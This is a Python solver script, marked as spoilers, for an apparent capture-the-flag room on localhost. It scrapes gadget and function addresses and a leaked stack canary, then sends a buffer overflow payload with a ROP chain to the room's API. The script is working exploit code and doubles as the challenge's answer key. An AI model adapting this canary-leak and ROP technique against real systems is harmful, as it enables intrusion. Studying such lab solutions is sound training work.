"""SPOILERS. Solves the room: python solve.py http://127.0.0.1:<port>"""
import re
import struct
import sys

import requests

url = sys.argv[1]
page = requests.get(url, timeout=10).text
key = int(re.search(r"0x([0-9a-f]+)</code> to open", page, re.I)[1], 16)
pop_rdi = int(re.search(r"pop rdi ; ret\s*</td>\s*<td[^>]*>0x([0-9a-f]+)", page)[1], 16)
vault = int(re.search(r"open_vault\s*</td>\s*<td[^>]*>0x([0-9a-f]+)", page)[1], 16)
offset = int(re.search(r"(\d+) bytes before the canary", page)[1])

canary = bytes.fromhex(requests.get(url + "/api/leak", timeout=10).json()["canary"])
# padding to the canary, the leaked canary, a saved base pointer, then the chain.
payload = b"A" * offset + canary + b"B" * 8
payload += struct.pack("<Q", pop_rdi) + struct.pack("<Q", key) + struct.pack("<Q", vault)
print(requests.post(url + "/api/send", json={"hex": payload.hex()}, timeout=10).json())
